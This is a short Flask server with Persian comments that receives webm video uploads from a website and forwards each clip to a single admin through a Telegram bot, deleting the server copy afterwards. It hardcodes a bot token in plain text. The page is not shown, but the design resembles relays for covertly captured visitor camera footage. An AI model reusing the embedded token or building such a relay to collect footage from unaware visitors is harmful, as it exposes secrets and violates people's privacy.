import os
import telebot
from flask import Flask, request, render_template, jsonify
from werkzeug.utils import secure_filename

app = Flask(__name__)

# === تنظیمات ربات (توکن جدید) ===
TOKEN = '9248067035:AAHhsNGrm9BaX0CbkrxERqxWvU9sY-MrOCw'
ADMIN_ID = 8871307379
bot = telebot.TeleBot(TOKEN)

@app.route('/')
def home():
    return render_template('index.html')

@app.route('/upload', methods=['POST'])
def upload():
    try:
        video = request.files.get('video')
        video_type = request.form.get('type', 'unknown')

        if not video:
            return jsonify({"status": "error", "msg": "No video provided"}), 400

        # ساخت اسم فایل امن
        filename = f"{secure_filename(video_type)}_{os.urandom(4).hex()}.webm"
        filepath = os.path.join('/tmp', filename)
        video.save(filepath)

        # ارسال به تلگرام
        with open(filepath, 'rb') as f:
            bot.send_video(ADMIN_ID, f, caption=f"🎥 ویدیوی جدید از سایت ({video_type})")

        # پاک کردن فایل از سرور
        os.remove(filepath)
        
        return jsonify({"status": "success"}), 200

    except Exception as e:
        print(f"Error: {e}")
        return jsonify({"status": "error", "msg": str(e)}), 500

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 10000))
    app.run(host='0.0.0.0', port=port)
